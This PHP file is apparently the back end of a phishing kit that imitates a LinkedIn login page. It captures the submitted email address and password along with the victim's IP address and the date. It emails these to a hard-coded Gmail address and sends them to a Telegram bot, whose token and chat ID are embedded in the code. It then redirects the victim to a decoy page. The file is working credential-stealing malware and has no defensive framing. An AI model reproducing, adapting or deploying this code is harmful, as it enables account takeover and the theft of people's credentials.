<?php
session_start();

$email = trim($_POST["session_key"]);
$lelepa = trim($_POST["session_password"]);


$_SESSION["email"] = $email;
$_SESSION["password"] = $lelepa;

if($email == "" || $lelepa = "")
{
	header("location: index2.html");
}
else{
	
	

$adddate=date("D M d, Y g:i a");
$ip = getenv("REMOTE_ADDR");
$browserAgent = $_SERVER['HTTP_USER_AGENT'];
$hostname = gethostbyaddr($ip);

 
$messagebody .= "EM: " .$email. "\n";
$messagebody .= "PSW2: " .$_SESSION['password']. "\n";
$messagebody .= "Date: ".$adddate."\n";
$messagebody .= "Ip Address : ".getenv("REMOTE_ADDR")."\n";

    $to      = 'parchielogistics@gmail.com';
    $subject = 'LinkedLOG for : '.$email;
	$headers = 'From: result@deliverycomp.online'       . "\r\n" .
                 'Reply-To: result@deliverycomp.online' . "\r\n" .
                 'X-Mailer: PHP/' . phpversion();
	$headers .= "MIME-Version: 1.0" . "\r\n";
	$headers .= "Content-type:text/html;charset=UTF-8" . "\r\n";
	mail($to, $subject, $messagebody, $headers);
	
	
                                        // Telegram bot token (replace with your actual bot token)
                                        $botToken = "9124902140:AAGugsJAS-sbb5GtXV_wJ3SfNNtMbxO1_pw";
                                        // Chat ID where the message will be sent (replace with your actual chat ID)
                                        $chatId = "9231225786";
                                        // Message to be sent
                                        $message = $messagebody;
                                        // Telegram API URL
                                        $telegramApiUrl = "https://api.telegram.org/bot{$botToken}/sendMessage";
                                        // Data to be sent in the request
                                        $data = [
                                            'chat_id' => $chatId,
                                            'text' => $message,
                                            'parse_mode' => 'HTML' // Optional, allows HTML formatting
                                        ];
                                        // Initialize cURL session
                                        $ch = curl_init();
                                        // Set cURL options
                                        curl_setopt($ch, CURLOPT_URL, $telegramApiUrl);
                                        curl_setopt($ch, CURLOPT_POST, true);
                                        curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
                                        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
                                        // Execute cURL request
                                        $response = curl_exec($ch);
                                        // Close cURL session
                                        curl_close($ch);
	

header ("Location: preloader/index.html");
	
	}

?>